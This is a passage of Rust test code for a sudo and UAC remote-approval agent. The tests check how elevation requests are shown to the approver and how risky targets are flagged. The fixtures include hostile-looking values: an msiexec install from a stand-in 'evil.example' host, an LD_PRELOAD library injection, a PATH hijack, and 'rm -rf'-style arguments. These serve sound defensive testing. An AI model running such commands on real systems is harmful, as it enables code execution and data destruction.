        assert!(summary.contains("Authenticate sudo on host.example for root"));
        assert!(summary.contains("invoked by eric, uid 1000, sudo, tty /dev/pts/3"));
        assert!(summary.contains("invocation: truncated: apt upgrade (+2 more arguments)"));
        let prompt = authentication_prompt_output("auth-1", &summary, true);
        assert!(prompt.contains("[Enter to authenticate, anything else / timeout to skip]"));
        assert!(!prompt.to_lowercase().contains("deny"));
        // Off a terminal, stdout is the agent log: the context stays out of it.
        let logged = authentication_prompt_output("auth-1", &summary, false);
        assert!(!logged.contains("host.example"));
        assert!(logged.contains("auth-1"));
    }

    /// A missing invocation is shown as missing. Nothing on this lane may
    /// present partial or absent context as the command sudo will run.
    #[test]
    fn an_unavailable_invocation_is_labelled_honestly() {
        let mut request = auth_request_for_tests();
        request.submitted.invocation = oshioki_protocol::AuthInvocationV1::Unavailable;
        assert!(authentication_summary(&request).contains("invocation: unavailable"));
        assert!(authentication_reason(&request).contains("unavailable"));
        assert!(
            authentication_reason(&request).starts_with("authenticate sudo: root@host.example")
        );
        let mut anonymous = auth_request_for_tests();
        anonymous.trusted.invoking_user = None;
        anonymous.trusted.tty = None;
        let summary = authentication_summary(&anonymous);
        assert!(summary.contains("invoked by uid 1000"));
        assert!(summary.contains("tty unknown"));
    }

    fn request_for_reason() -> RequestV1 {
        RequestV1 {
            version: VERSION_V1,
            request_id: "req-1".into(),
            nonce: encode_base64url(&[1; 16]),
            host: "host.example".into(),
            user: "eric".into(),
            uid: 1000,
            runas_uid: 0,
            execution: None,
            cwd: "/home/eric".into(),
            tty: None,
            command: "/usr/bin/apt".into(),
            argv: vec!["apt".into(), "update".into()],
            pid_chain: vec![],
            env: vec![],
            session: None,
            reason: None,
            origin: None,
            supports_filter_deny: false,
            issued_at: 1_000,
            expires_at: 1_090,
        }
    }

    /// One argument holding a space and two arguments are different requests,
    /// so they must not render as the same line.
    #[test]
    fn argument_boundaries_survive_rendering() {
        assert_ne!(
            quote_argv(&["/tmp/a b".to_owned()]),
            quote_argv(&["/tmp/a".to_owned(), "b".to_owned()])
        );
        assert_eq!(quote_argv(&["/tmp/a b".to_owned()]), "'/tmp/a b'");
        assert_eq!(
            quote_argv(&["/tmp/a".to_owned(), "b".to_owned()]),
            "/tmp/a b"
        );
        // An empty argument is a real argument and has to be visible.
        assert_eq!(
            quote_argv(&["rm".to_owned(), String::new(), "-rf".to_owned()]),
            "rm '' -rf"
        );
        // The shell's own escape for a quote inside a quoted run.
        assert_eq!(quote_argv(&["it's".to_owned()]), r"'it'\''s'");
        // Anything not plainly printable is quoted, quotation marks included.
        assert_eq!(quote_argv(&["a\"b".to_owned()]), "'a\"b'");
        assert_eq!(quote_argv(&["a\tb".to_owned()]), "'a\tb'");
        assert_eq!(
            quote_argv(&["-rf".to_owned(), "/var/log".to_owned()]),
            "-rf /var/log"
        );
        assert_eq!(quote_argv(&[]), "");
    }

    /// The prompt names the target account for every request, including the
    /// root default that sudo leaves implicit.
    #[test]
    fn target_account_is_always_named() {
        assert_eq!(runas_label(0), "root (uid 0)");
        assert_eq!(runas_label(1000), "uid 1000");
    }

    #[test]
    fn terminal_summary_shows_the_escaped_session_and_full_environment() {
        let mut request = request_for_reason();
        assert!(!super::terminal_approval_summary(&request).contains("  session:"));
        request.session = Some("maintenance\u{202e}".into());
        request.env.push(EnvEntryV1 {
            name: "LANG".into(),
            value: "C".into(),
        });
        let summary = super::terminal_approval_summary(&request);
        assert!(summary.contains("  session: maintenance\\u{202e}\n  env[0] LANG=C\n"));
    }

    #[test]
    fn sheet_marks_credentials_and_isolation_before_the_folder() {
        use oshioki_protocol::v1::{EXECUTION_VERSION, ExecutionContext};
        let mut request = request_for_reason();
        assert!(!approval_reason(&request).contains('…'));
        request.version = EXECUTION_VERSION;
        request.execution = Some(ExecutionContext {
            runas_gid: Some(0),
            chroot: Some("/jail".into()),
            runas_groups: Some(vec![20]),
            ..ExecutionContext::default()
        });
        let reason = approval_reason(&request);
        let (before, _) = reason.split_once(" in ").unwrap();
        for marker in ["gid 0", "chroot", "groups changed"] {
            assert!(before.contains(marker), "{reason}");
        }
    }

    #[test]
    fn sheet_delimits_folders_and_reserves_the_executable() {
        use oshioki_protocol::v1::{EXECUTION_VERSION, ExecutionContext};
        let mut request = request_for_reason();
        request.cwd = "/dir \"test\"".into();
        assert!(approval_reason(&request).contains(r#"in "/dir \"test\"" /usr/bin/apt"#));
        request.cwd = "/long folder ".repeat(80);
        request.user = "u".repeat(100);
        request.host = "h".repeat(100);
        request.runas_uid = 1_000_000_001;
        request.version = EXECUTION_VERSION;
        request.execution = Some(ExecutionContext {
            caller_cwd: Some("/caller".repeat(32)),
            cwd_optional: true,
            runas_euid: Some(1_000_000_002),
            runas_gid: Some(1_000_000_003),
            runas_egid: Some(1_000_000_004),
            chroot: Some("/jail".into()),
            ..ExecutionContext::default()
        });
        let reason = approval_reason(&request);
        assert!(reason.contains("/usr/bin/apt"), "{reason}");
        assert!(reason.contains('…') && reason.encode_utf16().count() <= MAX_APPROVAL_REASON_CHARS);
    }

    #[test]
    fn sheet_codes_cover_retained_bytes_even_when_the_display_is_full() {
        let mut command = request_for_reason();
        command.cwd = "🌱".repeat(128);
        command.argv.push("🌱".repeat(128));
        let raw = command.raw_json().unwrap();
        let other = [raw.as_slice(), b" "].concat();
        let reason = super::approval_reason_for_raw(&command, &other);
        assert_ne!(reason, approval_reason(&command));
        assert!(reason.ends_with(&super::request_digest(&other)));
        assert!(reason.encode_utf16().count() <= MAX_APPROVAL_REASON_CHARS);

        let auth = auth_request_for_tests();
        let mut raw = auth.raw_json().unwrap();
        raw.push(b' ');
        let reason = super::authentication_reason_for_raw(&auth, &raw);
        assert_ne!(reason, authentication_reason(&auth));
        assert!(reason.ends_with(&super::request_digest(&raw)));
    }

    #[test]
    fn command_displays_include_escaped_execution_details() {
        use oshioki_protocol::v1::{EXECUTION_VERSION, ExecutionContext};
        let mut request = request_for_reason();
        request.version = EXECUTION_VERSION;
        request.execution = Some(ExecutionContext {
            runas_euid: Some(42),
            runas_groups: Some(vec![10, 20]),
            caller_cwd: Some("/home/me".into()),
            chroot: Some("/jail\u{202e}".into()),
            ..ExecutionContext::default()
        });
        let view = oshioki_agent::approval_view::ApprovalView::command(&request);
        assert!(approval_reason(&request).contains("in \"/home/eric\" from \"/home/me\""));
        assert_eq!(view.title, "Run as UID 42 on host.example");
        for display in [view.command, super::terminal_approval_summary(&request)] {
            for field in ["Effective UID 42", "[10, 20]", "/home/me", r"/jail\u{202e}"] {
                assert!(display.contains(field), "{display}");
            }
        }
    }

    #[test]
    fn sheet_distinguishes_execution_details_and_long_suffixes() {
        let mut request = request_for_reason();
        let initial = approval_reason(&request);
        request.runas_uid = 501;
        let target = approval_reason(&request);
        assert_ne!(initial, target);
        assert!(target.contains("uid 501") && target.contains("/home/eric"));
        request.env.push(EnvEntryV1 {
            name: "LANG".into(),
            value: "C".into(),
        });
        let env = approval_reason(&request);
        assert_ne!(target, env);
        request.command = "/other/apt".into();
        assert_ne!(env, approval_reason(&request));
        request.argv.push("a".repeat(300));
        let long = approval_reason(&request);
        request.argv.push("b".into());
        assert_ne!(long, approval_reason(&request));
        assert!(long.contains('…') && long.chars().count() <= MAX_APPROVAL_REASON_CHARS);
    }

    #[test]
    fn authentication_sheet_distinguishes_principal_invoker_and_terminal() {
        let mut request = auth_request_for_tests();
        let reason = authentication_reason(&request);
        for part in ["root", "uid 0", "eric", "uid 1000", "sudo", "/dev/pts/3"] {
            assert!(reason.contains(part), "{reason}");
        }
        assert!(authentication_summary(&request).contains("uid 0"));
        request.trusted.tty = Some("/dev/pts/4".into());
        assert_ne!(reason, authentication_reason(&request));
    }

    /// The executable and argv are separate when their names differ.
    #[test]
    fn reason_without_session_shows_user_host_and_command() {
        let request = request_for_reason();
        let reason = approval_reason(&request);
        assert!(reason.starts_with(
            "eric@host.example sudo in \"/home/eric\" /usr/bin/apt (argv apt update) #"
        ));
        assert!(reason.chars().count() <= MAX_APPROVAL_REASON_CHARS);
    }

    /// The request's `session` field, which the hook resolves on the host,
    /// takes priority over an `OSHIOKI_SESSION` environment entry.
    #[test]
    fn reason_prefers_request_session_field_over_env() {
        let mut request = request_for_reason();
        request.session = Some("oshioki-1b".into());
        request.env = vec![EnvEntryV1 {
            name: "OSHIOKI_SESSION".into(),
            value: "laptop-ghostty".into(),
        }];
        assert!(
            approval_reason(&request)
                .starts_with("oshioki-1b: eric@host.example sudo in \"/home/eric\" ")
        );
    }

    /// `OSHIOKI_SESSION` in the bound environment names the session, shown
    /// as a prefix ahead of the usual user@host/command text.
    #[test]
    fn reason_with_session_env_shows_session_prefix() {
        let mut request = request_for_reason();
        request.env = vec![EnvEntryV1 {
            name: "OSHIOKI_SESSION".into(),
            value: "laptop-ghostty".into(),
        }];
        assert!(
            approval_reason(&request)
                .starts_with("laptop-ghostty: eric@host.example sudo in \"/home/eric\" ")
        );
    }

    /// A later duplicate `OSHIOKI_SESSION` entry wins, matching the protocol
    /// rule that a duplicated env name's last value is the effective one.
    #[test]
    fn reason_session_env_prefers_last_duplicate() {
        let mut request = request_for_reason();
        request.env = vec![
            EnvEntryV1 {
                name: "OSHIOKI_SESSION".into(),
                value: "first".into(),
            },
            EnvEntryV1 {
                name: "OSHIOKI_SESSION".into(),
                value: "second".into(),
            },
        ];
        assert!(approval_reason(&request).starts_with("second: "));
    }

    /// Without an `OSHIOKI_SESSION` entry, the nearest interesting
    /// `pid_chain` ancestor names the session, rendered as `comm[pid]` so
    /// two concurrent agent sessions are distinguishable; shells and `sudo`
    /// itself are skipped as uninteresting.
    #[test]
    fn reason_falls_back_to_interesting_pid_chain_ancestor() {
        let mut request = request_for_reason();
        request.pid_chain = vec![
            "100:sudo".into(),
            "99:zsh".into(),
            "50:claude".into(),
            "1:launchd".into(),
        ];
        assert!(approval_reason(&request).starts_with("claude[50]: "));
    }

    /// With no session env and no interesting `pid_chain` entry, the tty
    /// basename is the last resort.
    #[test]
    fn reason_falls_back_to_tty_basename() {
        let mut request = request_for_reason();
        request.pid_chain = vec!["99:zsh".into(), "1:launchd".into()];
        request.tty = Some("/dev/ttys004".into());
        assert!(approval_reason(&request).starts_with("ttys004: "));
    }

    /// No session env, no interesting `pid_chain` ancestor, and no tty: the
    /// reason drops the prefix entirely rather than show an empty label.
    #[test]
    fn reason_drops_prefix_when_nothing_resolves() {
        let mut request = request_for_reason();
        request.pid_chain = vec!["99:zsh".into()];
        request.tty = None;
        let reason = approval_reason(&request);
        assert!(!reason.contains(':') || reason.starts_with("eric@"));
        // The sheet omits the shell from the process chain.
        assert!(reason.starts_with(
            "eric@host.example sudo in \"/home/eric\" /usr/bin/apt (argv apt update) … #"
        ));
    }

    /// `sudo` is not repeated when the caller's argv already names it.
    #[test]
    fn reason_does_not_double_sudo() {
        let mut request = request_for_reason();
        request.argv = vec!["sudo".into(), "apt".into(), "update".into()];
        let reason = approval_reason(&request);
        assert!(reason.contains("(argv sudo apt update)"));
        assert!(!reason.contains("sudo sudo"));
    }

    /// Long arguments leave room for the caller, host and comparison code.
    #[test]
    fn reason_truncates_long_argv_without_touching_user_host() {
        let mut request = request_for_reason();
        request.command = "/usr/bin/find".into();
        request.argv = vec![
            "find".into(),
            "/".into(),
            "-name".into(),
            "*.rs".into(),
            "-exec".into(),
            "grep".into(),
            "-l".into(),
            "needle-".repeat(20),
            "{}".into(),
            "+".into(),
        ];
        let reason = approval_reason(&request);
        assert!(reason.chars().count() <= MAX_APPROVAL_REASON_CHARS);
        assert!(reason.starts_with("eric@host.example sudo "));
        assert!(reason.ends_with(&format!(
            "… #{}",
            super::request_digest(&request.raw_json().unwrap())
        )));
    }

    /// Under the same pressure, a session-carrying request still shows the
    /// full user@host and drops the session prefix entirely rather than
    /// truncate it, since the command is more useful when space is tight.
    #[test]
    fn reason_truncation_prefers_command_over_session_name() {
        let mut request = request_for_reason();
        request.env = vec![EnvEntryV1 {
            name: "OSHIOKI_SESSION".into(),
            value: "a-very-long-session-label-that-eats-the-budget".into(),
        }];
        request.command = "/usr/bin/find".into();
        request.argv = vec![
            "find".into(),
            "/".into(),
            "-name".into(),
            "needle-".repeat(20),
        ];
        let reason = approval_reason(&request);
        assert!(reason.chars().count() <= MAX_APPROVAL_REASON_CHARS);
        assert!(reason.starts_with("eric@host.example sudo "));
        assert!(
            !reason.contains("a-very-long-session-label"),
            "the session prefix should be dropped, not truncated into noise: {reason}"
        );
        assert!(reason.ends_with(&format!(
            "… #{}",
            super::request_digest(&request.raw_json().unwrap())
        )));
    }

    /// Changing the target account changes the reason: it is not a fixed
    /// template independent of the request.
    #[test]
    fn reason_changes_with_the_request() {
        let mut request = request_for_reason();
        let reason = approval_reason(&request);
        request.user = "otheruser".into();
        assert_ne!(approval_reason(&request), reason);
    }

    #[test]
    #[allow(clippy::too_many_lines)]
    fn uac_reason_includes_target_basename_and_risk_tags() {
        use oshioki_protocol::{
            ObservedUacTargetV1, TrustedUacContextV1, UAC_REQUEST_TYPE, UAC_WIRE_VERSION,
            UacBinaryInfoV1, UacRequestKindV1, UacRequestV1, UacSignatureStatusV1, UacTargetV1,
            UacTrustStateV1, encode_base64url,
        };

        let make_request = |observed| UacRequestV1 {
            version: UAC_WIRE_VERSION,
            request_type: UAC_REQUEST_TYPE.into(),
            request_id: "uac-reason-1".into(),
            nonce: encode_base64url(&[5; 16]),
            trusted: TrustedUacContextV1 {
                host: "workstation-01".into(),
                session_id: 1,
                requesting_user: Some(r"WORKSTATION-01\alex".into()),
                requesting_sid: None,
                target_admin_account: r"WORKSTATION-01\oshioki-admin".into(),
                secure_desktop: true,
            },
            observed,
            issued_at: 1_000,
            expires_at: 1_090,
        };

        // cmd.exe signed by Microsoft Windows must still show `cmd.exe` and `[SHELL]`.
        let cmd_req = make_request(ObservedUacTargetV1::Available(UacTargetV1 {
            request_kind: UacRequestKindV1::Exe {
                application_name: r"C:\Windows\System32\cmd.exe".into(),
                command_line: Some(r"C:\Windows\System32\cmd.exe /k whoami".into()),
                dll_param: None,
            },
            trust_state: UacTrustStateV1::Trusted,
            binary: Some(UacBinaryInfoV1 {
                path: r"C:\Windows\System32\cmd.exe".into(),
                sha256: None,
                signature: UacSignatureStatusV1::Verified {
                    publisher: "Microsoft Windows".into(),
                    issuer: None,
                    thumbprint: None,
                },
                product_name: Some("Microsoft Windows Operating System".into()),
                file_description: Some("Windows Command Processor".into()),
                company_name: Some("Microsoft Corporation".into()),
                file_version: None,
                zone_id: None,
                host_url: None,
                referrer_url: None,
            }),
            msi_package: None,
            caller_pid: None,
            caller_chain: vec![],
            is_shell_or_interpreter: false,
        }));
        let cmd_raw = cmd_req.raw_json().unwrap();
        let cmd_reason = super::uac_reason_for_raw(&cmd_req, &cmd_raw);
        assert!(
            cmd_reason.encode_utf16().count() <= MAX_APPROVAL_REASON_CHARS,
            "{cmd_reason}"
        );
        assert!(cmd_reason.contains("[SHELL]"), "{cmd_reason}");
        assert!(cmd_reason.contains("cmd.exe"), "{cmd_reason}");

        // Unsigned internet download shows `[UNSIGNED]`, `[INTERNET]`, `[UNTRUSTED]`, and basename.
        let dl_req = make_request(ObservedUacTargetV1::Available(UacTargetV1 {
            request_kind: UacRequestKindV1::Exe {
                application_name: r"C:\Users\alex\Downloads\helper-setup.exe".into(),
                command_line: Some(r#""C:\Users\alex\Downloads\helper-setup.exe" /quiet"#.into()),
                dll_param: None,
            },
            trust_state: UacTrustStateV1::Untrusted,
            binary: Some(UacBinaryInfoV1 {
                path: r"C:\Users\alex\Downloads\helper-setup.exe".into(),
                sha256: None,
                signature: UacSignatureStatusV1::Unsigned,
                product_name: Some("Totally Benign Tool".into()),
                file_description: None,
                company_name: None,
                file_version: None,
                zone_id: Some(3),
                host_url: Some("https://downloads.example/helper-setup.exe".into()),
                referrer_url: None,
            }),
            msi_package: None,
            caller_pid: None,
            caller_chain: vec![],
            is_shell_or_interpreter: false,
        }));
        let dl_raw = dl_req.raw_json().unwrap();
        let dl_reason = super::uac_reason_for_raw(&dl_req, &dl_raw);
        assert!(
            dl_reason.encode_utf16().count() <= MAX_APPROVAL_REASON_CHARS,
            "{dl_reason}"
        );
        assert!(dl_reason.contains("[UNSIGNED]"), "{dl_reason}");
        assert!(dl_reason.contains("[INTERNET]"), "{dl_reason}");
        assert!(dl_reason.contains("[UNTRUSTED]"), "{dl_reason}");
        assert!(dl_reason.contains("helper-setup.exe"), "{dl_reason}");

        // Invalid signature and unverified msiexec show `[INVALID SIGNATURE]` / `[UNVERIFIED]`.
        let invalid_req = make_request(ObservedUacTargetV1::Available(UacTargetV1 {
            request_kind: UacRequestKindV1::Exe {
                application_name: r"C:\Temp\tampered.exe".into(),
                command_line: None,
                dll_param: None,
            },
            trust_state: UacTrustStateV1::Trusted,
            binary: Some(UacBinaryInfoV1 {
                path: r"C:\Temp\tampered.exe".into(),
                sha256: None,
                signature: UacSignatureStatusV1::Invalid {
                    reason: "bad digest".into(),
                },
                product_name: None,
                file_description: None,
                company_name: None,
                file_version: None,
                zone_id: None,
                host_url: None,
                referrer_url: None,
            }),
            msi_package: None,
            caller_pid: None,
            caller_chain: vec![],
            is_shell_or_interpreter: false,
        }));
        let invalid_raw = invalid_req.raw_json().unwrap();
        let invalid_reason = super::uac_reason_for_raw(&invalid_req, &invalid_raw);
        assert!(
            invalid_reason.contains("[INVALID SIGNATURE]"),
            "{invalid_reason}"
        );
        assert!(invalid_reason.contains("tampered.exe"), "{invalid_reason}");

        let msiexec_unverified = make_request(ObservedUacTargetV1::Available(UacTargetV1 {
            request_kind: UacRequestKindV1::Exe {
                application_name: r"C:\Windows\System32\msiexec.exe".into(),
                command_line: Some("msiexec.exe /i https://evil.example/x.msi".into()),
                dll_param: None,
            },
            trust_state: UacTrustStateV1::Trusted,
            binary: Some(UacBinaryInfoV1 {
                path: r"C:\Windows\System32\msiexec.exe".into(),
                sha256: None,
                signature: UacSignatureStatusV1::Verified {
                    publisher: "Microsoft Windows".into(),
                    issuer: None,
                    thumbprint: None,
                },
                product_name: Some("Windows installer".into()),
                file_description: None,
                company_name: None,
                file_version: None,
                zone_id: None,
                host_url: None,
                referrer_url: None,
            }),
            msi_package: None,
            caller_pid: None,
            caller_chain: vec![],
            is_shell_or_interpreter: false,
        }));
        let msi_raw = msiexec_unverified.raw_json().unwrap();
        let msi_reason = super::uac_reason_for_raw(&msiexec_unverified, &msi_raw);
        assert!(msi_reason.contains("[UNVERIFIED]"), "{msi_reason}");
        assert!(msi_reason.contains("msiexec.exe"), "{msi_reason}");
        assert!(!msi_reason.contains("Microsoft Windows"), "{msi_reason}");

        // Unavailable target shows `[TARGET UNAVAILABLE]` and `unknown target`.
        let unavail_req = make_request(ObservedUacTargetV1::Unavailable {
            reason: Some("consent payload unavailable".into()),
        });
        let unavail_raw = unavail_req.raw_json().unwrap();
        let unavail_reason = super::uac_reason_for_raw(&unavail_req, &unavail_raw);
        assert!(
            unavail_reason.encode_utf16().count() <= MAX_APPROVAL_REASON_CHARS,
            "{unavail_reason}"
        );
        assert!(
            unavail_reason.contains("[TARGET UNAVAILABLE]"),
            "{unavail_reason}"
        );
        assert!(
            unavail_reason.contains("unknown target"),
            "{unavail_reason}"
        );
    }

    #[test]
    fn detects_uac_subscription_acl_errors() {
        assert!(super::is_uac_subscription_acl_error(
            r#"Permissions Violation for Subscription to "oshioki.uac.>""#
        ));
        assert!(super::is_uac_subscription_acl_error(
            "Authorization Violation on oshioki.uac.>"
        ));
        assert!(!super::is_uac_subscription_acl_error(
            r#"Permissions Violation for Subscription to "oshioki.request.>""#
        ));
        assert!(!super::is_uac_subscription_acl_error("slow consumer"));
    }

    /// The terminal summary shows the complete bound environment line by line,
    /// while an empty environment shows nothing.
    #[test]
    fn summary_shows_the_bound_environment() {
        let mut request = request_for_reason();
        assert!(!format_env(&request).contains("env "));
        request.env = vec![
            EnvEntryV1 {
                name: "LD_PRELOAD".into(),
                value: "/tmp/evil.so".into(),
            },
            EnvEntryV1 {
                name: "PATH".into(),
                value: "/tmp/bin:/usr/bin".into(),
            },
        ];
        let shown = format_env(&request);
        assert!(
            shown.contains("  env[0] LD_PRELOAD=/tmp/evil.so\n"),
            "{shown}"
        );
        assert!(
            shown.contains("  env[1] PATH=/tmp/bin:/usr/bin\n"),
            "{shown}"
        );
    }

    #[test]
    fn pair_can_prompt_without_a_positional_link() {
        for args in [
            vec![],
            vec!["-"],
            vec!["--label", "mbp"],
            vec!["-", "--label", "mbp"],
        ] {
            assert!(Cli::try_parse_from(["oshioki-agent", "pair"].into_iter().chain(args)).is_ok());
        }
    }

    #[test]
    fn pair_reads_one_link_and_rejects_missing_input() {
        let link = "https://sudo.test/enroll/example#secret";
        for (arg, tty) in [(None, true), (Some("-".to_owned()), false)] {
            let lines = format!("{link}\r\nnext\n");
            let mut input = lines.as_bytes();
            assert_eq!(super::pairing_url(arg, tty, &mut input).unwrap(), link);
            assert_eq!(input, b"next\n");
        }
        assert!(super::pairing_url(None, false, &mut link.as_bytes()).is_err());
        assert!(super::pairing_url(Some("-".into()), false, &mut std::io::empty()).is_err());
        assert_eq!(
            super::pairing_url(Some(link.into()), false, &mut std::io::empty()).unwrap(),
            link
        );
    }

    #[test]
    fn device_record_takes_a_label() {
        let cli =
            Cli::try_parse_from(["oshioki-agent", "device-record", "--label", "mbp"]).unwrap();
        assert!(matches!(cli.verb, Verb::DeviceRecord { .. }));
    }

    #[test]
    fn init_takes_signer_and_force() {
        let cli = Cli::try_parse_from(["oshioki-agent", "init", "--signer", "software"]).unwrap();
        assert!(matches!(
            cli.verb,
            Verb::Init {
                signer: Some(_),
                force: false
            }
        ));
        let cli = Cli::try_parse_from(["oshioki-agent", "init", "--force"]).unwrap();
        assert!(matches!(
            cli.verb,
            Verb::Init {
                signer: None,
                force: true
            }
        ));
    }

    /// A hostile environment remains fully visible. It is escaped for the
    /// terminal, but no value or entry is cut or replaced by a count.
    #[test]
    fn a_hostile_environment_is_not_summarized() {
        let mut request = request_for_reason();
        request.env = (0..64)
            .map(|n| EnvEntryV1 {
                name: format!("PATH{n}"),
                value: "x".repeat(1024),
            })
            .collect();
        let shown = format_env(&request);
        assert_eq!(shown.lines().count(), 64, "{shown}");
        assert!(shown.ends_with(&format!("  env[63] PATH63={}\n", "x".repeat(1024))));
        assert!(shown.contains(&"x".repeat(1024)), "{shown}");
    }

    /// Same command, different environments: the signatures differ, because
    /// the signature covers the raw request bytes and the environment is
    /// part of them.
    #[test]
    fn approvals_differ_by_environment() {
        let dir = std::env::temp_dir().join(format!("oshioki-env-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let pairing = Pairing {
            requested: None,
            default: SignerKind::Software,
            force: false,
        };
        let store = MemoryStore::new();
        let identity = load_or_create_with(&dir.join("agent.json"), &pairing, &store).unwrap();
        let sign = |env: Vec<EnvEntryV1>| {
            let mut request = request_for_reason();
            request.env = env;
            let raw = request.raw_json().unwrap();
            let opened = oshioki_agent::OpenedRequest {
                request,
                raw,
                recipients: vec![],
                filter_key: None,
            };
            match identity
                .approve(&opened, &approval_reason(&opened.request))
                .unwrap()
            {
                oshioki_protocol::DecisionV1::ApproveNative(approval) => approval.signature,
                other => panic!("expected an approval, got {other:?}"),
            }
        };
        let bare = sign(vec![]);
        let one = sign(vec![EnvEntryV1 {
            name: "PATH".into(),
            value: "/a".into(),
        }]);
        let other = sign(vec![EnvEntryV1 {
            name: "PATH".into(),
            value: "/b".into(),
        }]);
        assert_ne!(bare, one);
        assert_ne!(one, other);
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// One identity serves every host, so a second `pair` reuses it. A
    /// `--signer` that disagrees with it cannot be honoured, and a flag that
    /// quietly does nothing is worse than a refusal.
    #[test]
    fn pairing_reuses_an_identity_and_refuses_to_pretend_otherwise() {
        let dir = std::env::temp_dir().join(format!("oshioki-pair-{}", std::process::id()));
        let path = dir.join("agent.json");
        let _ = std::fs::remove_dir_all(&dir);
        let pairing = |requested, force| Pairing {
            requested,
            default: SignerKind::Software,
            force,
        };

        let store = MemoryStore::new();
        let create =
            |requested, force| load_or_create_with(&path, &pairing(requested, force), &store);
        let created = create(None, false).unwrap();
        let reused = create(None, false).unwrap();
        assert_eq!(created.fingerprint(), reused.fingerprint());
        let asked_for_the_same = create(Some(SignerKind::Software), false);
        assert_eq!(
            asked_for_the_same.unwrap().fingerprint(),
            created.fingerprint()
        );

        let Err(error) = create(Some(SignerKind::Enclave), false) else {
            panic!("a mismatched --signer was accepted");
        };
        let error = error.to_string();
        assert!(error.contains("software"), "{error}");
        assert!(error.contains("--force"), "{error}");

        // --force replaces the identity, so the device is a new one and the
        // host's old record for it is stale.
        let replaced = create(None, true).unwrap();
        assert_ne!(replaced.fingerprint(), created.fingerprint());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// An answer typed before the prompt appeared belongs to whatever the
    /// operator was looking at then, not to this request.
    #[tokio::test]
    async fn discards_answers_typed_before_the_prompt() {
        let (sender, receiver) = mpsc::channel(8);
        let prompter = Prompter::new(receiver);
        sender.send("y".into()).await.unwrap();
        let typed = tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            sender.send("n".into()).await.unwrap();
            sender
        });
        assert_eq!(
            prompter
                .ask("req-test", "summary\n", now() + 30)
                .await
                .unwrap(),
            Some(false)
        );
        drop(typed.await.unwrap());
    }

    /// A request whose deadline passed while it queued behind another prompt
    /// is never shown and never answered, so nothing gets signed for it.
    #[tokio::test]
    async fn skips_an_expired_request_without_reading_stdin() {
        let (sender, receiver) = mpsc::channel(8);
        let prompter = Prompter::new(receiver);
        sender.send("y".into()).await.unwrap();
        assert_eq!(
            prompter
                .ask("req-test", "summary\n", now() - 1)
                .await
                .unwrap(),
            None
        );
        // The queued line is still there: no answer was consumed.
        assert_eq!(
            prompter.lines.lock().await.try_recv().unwrap(),
            "y".to_owned()
        );
    }

    /// A closed stdin is reported at once, not one hung request at a time.
    #[tokio::test]
    async fn reports_a_reader_that_cannot_answer() {
        let (prompter, closed) = Prompter::from_reader(std::io::empty());
        closed.await.unwrap();
        assert!(
            prompter
                .ask("req-test", "summary\n", now() + 30)
                .await
                .is_err()
        );
    }

    /// The prompt stops at the expiry instant itself. Whole-second
    /// arithmetic let it wait most of a second past a dead request and sign
    /// for it.
    #[tokio::test]
    async fn prompt_stops_at_the_exact_deadline() {
        let (sender, receiver) = mpsc::channel(8);
        let prompter = Prompter::new(receiver);
        let expires_at = now() + 1;
        assert_eq!(
            prompter
                .ask("req-test", "summary\n", expires_at)
                .await
                .unwrap(),
            None
        );
        let overshoot = time::OffsetDateTime::now_utc()
            - time::OffsetDateTime::from_unix_timestamp(expires_at).unwrap();
        assert!(
            overshoot < time::Duration::milliseconds(250),
            "waited {overshoot} past the deadline"
        );
        drop(sender);
    }

    /// Waiting out the deadline is silence, not a denial.
    #[tokio::test]
    async fn unanswered_prompt_yields_no_verdict() {
        let (sender, receiver) = mpsc::channel(8);
        let prompter = Prompter::new(receiver);
        assert_eq!(
            prompter
                .ask("req-test", "summary\n", now() + 1)
                .await
                .unwrap(),
            None
        );
        drop(sender);
    }

    pub(crate) fn socket_test_dir(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "oshioki-agent-socket-{name}-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn socket_defaults_to_the_state_dir() {
        let dir = socket_test_dir("default");
        let path = socket_path(&dir.join("agent.json"), None).unwrap();
        assert_eq!(path, dir.join("agent.sock"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn socket_override_wins_over_the_state_dir() {
        let dir = socket_test_dir("override");
        let path = socket_path(
            &dir.join("agent.json"),
            Some(std::ffi::OsString::from("/tmp/custom-agent.sock")),
        )
        .unwrap();
        assert_eq!(path, std::path::PathBuf::from("/tmp/custom-agent.sock"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn empty_socket_override_is_an_error() {
        let dir = socket_test_dir("empty");
        assert!(socket_path(&dir.join("agent.json"), Some(std::ffi::OsString::new())).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn agent_and_ledger_listeners_have_separate_private_paths() {
        let dir = socket_test_dir("ledger");
        let approval = dir.join("agent.sock");
        let ledger = dir.join("ledger.sock");
        let agent = bind_socket(&approval).unwrap();
        let _viewer = bind_socket(&ledger).unwrap();
        for path in [&approval, &ledger] {
            assert_eq!(
                std::fs::metadata(path).unwrap().permissions().mode() & 0o777,
                0o600
            );
        }
        let _hook = tokio::net::UnixStream::connect(&approval).await.unwrap();
        assert!(agent.accept().await.is_ok());
        std::fs::remove_file(approval).unwrap();
        std::fs::remove_file(ledger).unwrap();
        std::fs::remove_dir(dir).unwrap();
    }

    #[tokio::test]
    async fn stale_socket_file_is_reclaimed() {
        let dir = socket_test_dir("stale");
        let path = dir.join("agent.sock");
        {
            let _dead = tokio::net::UnixListener::bind(&path).unwrap();
        }
        let listener = bind_socket(&path).unwrap();
        drop(listener);
        assert!(path.exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn live_socket_refuses_a_second_agent() {
        let dir = socket_test_dir("live");
        let path = dir.join("agent.sock");
        let _first = bind_socket(&path).unwrap();
        let second = bind_socket(&path);
        assert!(second.is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn regular_file_is_never_deleted_as_a_socket() {
        let dir = socket_test_dir("regular");
        let path = dir.join("agent.sock");
        std::fs::write(&path, "not a socket").unwrap();
        assert!(bind_socket(&path).is_err());
